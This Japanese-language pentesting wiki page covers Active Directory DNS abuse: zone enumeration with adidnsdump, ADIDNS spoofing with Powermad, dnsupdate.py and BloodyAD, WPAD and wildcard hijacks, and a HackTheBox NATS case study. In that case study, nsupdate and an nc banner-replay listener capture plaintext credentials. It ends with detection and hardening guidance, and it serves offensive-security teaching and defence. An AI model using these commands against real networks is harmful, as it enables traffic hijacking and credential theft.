# <span class="translation-source-anchor" id="ad-dns-records"></span>AD DNSレコード

{{#include ../../banners/hacktricks-training.md}}

既定では、Active Directory の**すべてのユーザー**が、ゾーン転送と同様に、ドメインまたはフォレストの DNS ゾーン内の**すべての DNS レコードを列挙**できます（AD 環境では、ユーザーは DNS ゾーンの子オブジェクトを一覧表示できます）。

ツール[**adidnsdump**](https://github.com/dirkjanm/adidnsdump)を使うと、内部ネットワークの偵察を目的として、ゾーン内の**すべての DNS レコード**を**列挙**し、**エクスポート**できます 内部ネットワークの偵察を目的として。<sup>[[4]](#references)</sup>

```bash
git clone https://github.com/dirkjanm/adidnsdump
cd adidnsdump
pip install .

# Enumerate the default zone and resolve the "hidden" records
adidnsdump -u domain_name\\username ldap://10.10.10.10 -r

# Quickly list every zone (DomainDnsZones, ForestDnsZones, legacy zones,…)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --print-zones

# Dump a specific zone (e.g. ForestDnsZones)
adidnsdump -u domain_name\\username ldap://10.10.10.10 --zone _msdcs.domain.local -r

cat records.csv
```

>  adidnsdump v1.4.0（2025年4月）では、JSON/Greppable（`--json`）出力、マルチスレッド DNS 解決、LDAPS 接続時の TLS 1.2/1.3 対応が追加されました  

詳細については[https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)<sup>[[4]](#references)</sup>をお読みください

---

## <span class="translation-source-anchor" id="creating--modifying-records-adidns-spoofing"></span>レコードの作成／変更（ADIDNS スプーフィング）

既定では、**Authenticated Users** グループにゾーンの DACL 上の**Create Child**権限があるため、ドメインアカウント（またはコンピューターアカウント）であれば、誰でも追加のレコードを登録できます。これは、トラフィックの乗っ取り、NTLM リレーの強制、さらにはドメイン全体の侵害に悪用される可能性があります。

### <span class="translation-source-anchor" id="powermad--invoke-dnsupdate-powershell"></span>PowerMad / Invoke-DNSUpdate（PowerShell）

```powershell
Import-Module .\Powermad.ps1

# Add A record evil.domain.local → attacker IP
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Verbose

# Delete it when done
Invoke-DNSUpdate -DNSType A -DNSName evil -DNSData 10.10.14.37 -Delete -Verbose
```

### <span class="translation-source-anchor" id="impacket--dnsupdatepy--python"></span>Impacket – dnsupdate.py（Python）

```bash
# add/replace an A record via secure dynamic-update
python3 dnsupdate.py -u 'DOMAIN/user:Passw0rd!' -dc-ip 10.10.10.10 -action add -record evil.domain.local -type A -data 10.10.14.37
```

*（dnsupdate.py は Impacket ≥0.12.0 に同梱されています）*

### BloodyAD

```bash
bloodyAD -u DOMAIN\\user -p 'Passw0rd!' --host 10.10.10.10 dns add A evil 10.10.14.37
```

---

## <span class="translation-source-anchor" id="common-attack-primitives"></span>一般的な攻撃手法

1. **ワイルドカードレコード** – `*.<zone>`AD DNS サーバーを、LLMNR/NBNS スプーフィングと同様の、企業全体を対象とする応答サーバーにします。NTLM ハッシュの取得や、LDAP/SMB へのリレーに悪用できます。（WINS ルックアップが無効である必要があります。）<sup>[[1]](#references)</sup>    
2. **WPAD ハイジャック** – `wpad`を追加する（または攻撃者のホストを指す**NS**レコードを追加して Global-Query-Block-List を回避する）ことで、外向きの HTTP リクエストを透過的にプロキシし、認証情報を収集します。Microsoft はワイルドカード／DNAME の回避手法にパッチを適用しました（CVE-2018-8320）が、**NS レコードは今も有効です**。<sup>[[1]](#references)</sup>    
3. **古いエントリの乗っ取り** – 以前ワークステーションに割り当てられていた IP アドレスを取得すると、関連する DNS エントリは引き続き名前解決されます。これにより、DNS に一切触れることなく、リソースベースの制約付き委任や Shadow Credentials 攻撃が可能になります。    
4. **DHCP → DNS スプーフィング** – 既定の Windows DHCP+DNS 構成では、同じサブネット上の未認証の攻撃者が、動的 DNS 更新を発生させる偽造 DHCP リクエストを送信することで、既存の A レコード（ドメインコントローラーを含む）を上書きできます（Akamai「DDSpoof」、2023年）。これにより Kerberos/LDAP に対する中間者攻撃が可能になり、ドメイン全体の乗っ取りにつながるおそれがあります。<sup>[[2]](#references)</sup>    
5. **Certifried（CVE-2022-26923）** – 自分が制御するマシンアカウントの`dNSHostName`を変更し、一致する A レコードを登録してから、その名前の証明書を要求し、DC になりすまします。**Certipy**や**BloodyAD**などのツールを使えば、一連の処理を完全に自動化できます。  

[シリアル化されたターゲット情報](../ntlm/README.md#ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073)を含む AD DNS レコードは、条件付きリレーチェーンの一部となる可能性があります。実行者にはレコード作成権限に加え、ターゲットコンピューターにその名前宛ての認証を行わせる強制手段と、その認証を受け入れるリレー先が必要です。リレー先のプロトコルは個別に評価してください。受信接続で SMB 署名が有効であっても、それだけでは HTTPS の WinRM 接続先がリレーを受け入れるかどうかは判断できません。パッチレベル、名前の処理方法、Extended Protection、サービス構成によって、結果は変わることがあります。

---

### <span class="translation-source-anchor" id="internal-service-hijacking-via-stale-dynamic-records-nats-case-study"></span>古い動的レコードを介した内部サービスの乗っ取り（NATS の事例研究）

動的更新がすべての認証済みユーザーに許可されたままだと、**登録解除されたサービス名を再取得し、攻撃者のインフラを指すように設定できます**。Mirage HTB DCでは、DNSのスカベンジング後にホスト名 `nats-svc.mirage.htb` が公開されていたため、低権限ユーザーでも次のことが可能でした。<sup>[[3]](#references)</sup>

1. **レコードが存在しないことを確認し**、`dig` で SOA を調べます。:

```bash
dig @dc01.mirage.htb nats-svc.mirage.htb
```

2. **レコードを再作成し**、自分が制御する外部/VPN インターフェースを向くようにします。:

```bash
nsupdate
> server 10.10.11.78
> update add nats-svc.mirage.htb 300 A 10.10.14.2
> send
```

3. **平文のサービスになりすまします**。NATS クライアントは認証情報を送信する前に `INFO { ... }` バナーを1つ受け取ることを想定しているため、実際のブローカーから正規のバナーをコピーするだけで、シークレットを収集できます。:

```bash
# Capture a single INFO line from the real service and replay it to victims
nc 10.10.11.78 4222 | head -1 | nc -lnvp 4222
```

乗っ取られた名前を解決するクライアントは、JSON の `CONNECT` フレーム（`"user"`/`"pass"` を含む）をただちにリスナーへ漏らします。攻撃者ホストで公式の `nats-server -V` バイナリを実行する、ログの秘匿化を無効にする、あるいは Wireshark でセッションを盗聴するだけで、同じ平文の認証情報が得られます。TLS は必須ではなかったためです。

4. **取得した認証情報を使って侵入を広げます** – Mirageでは、盗んだ NATS アカウントで JetStream にアクセスでき、再利用可能な AD のユーザー名/パスワードを含む過去の認証イベントを閲覧できました。

この手法は、保護されていない TCP ハンドシェイクに依存する、AD と統合されたあらゆるサービス（HTTP API、RPC、MQTT など）に当てはまります。DNS レコードが乗っ取られると、攻撃者がサービスそのものになります。
ブローカー側の列挙と保持メッセージのワークフローについては、[NATS / JetStream のペンテスト](../../network-services-pentesting/4222-pentesting-nats.md)を参照してください。

---

## <span class="translation-source-anchor" id="detection--hardening"></span>検知と強化

* 機密性の高いゾーンでは、**認証されたユーザー**に*すべての子オブジェクトの作成*権限を与えず、DHCP が使用する専用アカウントに動的更新を委任します。
* 動的更新が必要な場合は、ゾーンを **Secure-only** に設定し、DHCP で **Name Protection** を有効にして、所有者であるコンピューターオブジェクトのみが自身のレコードを上書きできるようにします。
* DNS Server のイベント ID 257/252（動的更新）、770（ゾーン転送）、および `CN=MicrosoftDNS,DC=DomainDnsZones` への LDAP 書き込みを監視します。
* 危険な名前（`wpad`、`isatap`、`*`）を、意図的に無害なレコードまたは Global Query Block List でブロックします。
* DNS サーバーにパッチを適用した状態に保ちます。たとえば、RCE 脆弱性 CVE-2024-26224 および CVE-2024-26231 は **CVSS 9.8** に達し、ドメインコントローラーに対してリモートから悪用できます。  



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [ADIDNS再考 - WPAD、GQBL、その他](https://www.netspi.com/blog/technical-blog/network-pentesting/adidns-revisited/)（2018年、ワイルドカード/WPAD攻撃に関する今なお定番の参考資料）
- [2] [DHCP DNS動的更新の悪用によるDNSレコードの偽装](https://www.akamai.com/blog/security-research/spoofing-dns-by-abusing-dhcp)（2023年12月）
- [3] [HackTheBox Mirage: NFSの情報漏えい、動的DNSの悪用、NATS認証情報の窃取、JetStreamのシークレット、Kerberoastingを連鎖させる](https://0xdf.gitlab.io/2025/11/22/htb-mirage.html)
- [4] [ゾーンを探る: adidnsdumpを使ったActive Directory DNSのダンプ](https://dirkjanm.io/getting-in-the-zone-dumping-active-directory-dns-with-adidnsdump/)
{{#include ../../banners/hacktricks-training.md}}
